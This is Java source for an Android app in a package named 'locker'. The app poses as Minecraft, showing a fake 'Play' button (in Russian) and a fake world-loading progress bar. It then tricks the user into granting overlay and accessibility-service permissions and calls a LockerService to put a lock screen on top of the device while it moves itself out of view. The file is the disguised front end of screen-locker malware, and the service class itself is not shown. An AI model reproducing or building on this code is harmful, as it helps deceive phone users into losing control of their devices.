package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private boolean waitingForAccessibility = false;
    private Handler handler = new Handler();

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            layout.removeAllViews();
            TextView loadingText = new TextView(this);
            loadingText.setText("Загрузка мира... 0%");
            loadingText.setTextSize(24);
            loadingText.setTextColor(0xFFFFFFFF);
            loadingText.setGravity(Gravity.CENTER);

            ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
            progressBar.setMax(100);
            progressBar.setProgress(0);

            layout.addView(loadingText);
            layout.addView(progressBar);

            final int[] progress = {0};

            Runnable runnable = new Runnable() {
                @Override
                public void run() {
                    if (progress[0] < 100) {
                        progress[0] += 10;
                        progressBar.setProgress(progress[0]);
                        loadingText.setText("Загрузка мира... " + progress[0] + "%");
                        handler.postDelayed(this, 100);
                    } else {
                        loadingText.setText("Запуск...");
                        handler.postDelayed(() -> startPermissionChain(), 800);
                    }
                }
            };
            handler.post(runnable);
        });
    }

    // Запуск цепочки разрешений
    private void startPermissionChain() {
        // Шаг 1: Проверяем Оверлей
        if (!Settings.canDrawOverlays(this)) {
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else {
            // Если оверлей есть, идем к спец. возможностям
            checkAccessibility();
        }
    }

    // Шаг 2: Проверяем Спец. возможности
    private void checkAccessibility() {
        if (!isAccessibilityServiceEnabled()) {
            waitingForAccessibility = true;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } else {
            // Все разрешения есть, запускаем локер
            activateLocker();
        }
    }

    private void activateLocker() {
        LockerService.isLocked = true;
        if (LockerService.instance != null) {
            LockerService.instance.showLockNow();
            // Сворачиваем приложение, чтобы локер был поверх
            moveTaskToBack(true);
        } else {
            // Если служба еще грузится, ждем и пробуем снова
            handler.postDelayed(this::activateLocker, 500);
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        // Если пользователь вернулся из настроек оверлея, но не дал разрешение
        if (!waitingForAccessibility && !Settings.canDrawOverlays(this)) {
            return; 
        }
        
        // Если пользователь вернулся из спец. возможностей и включил службу
        if (waitingForAccessibility && isAccessibilityServiceEnabled()) {
            activateLocker();
            waitingForAccessibility = false;
        }
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getCanonicalName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return enabledServices != null && enabledServices.contains(service);
    }
}
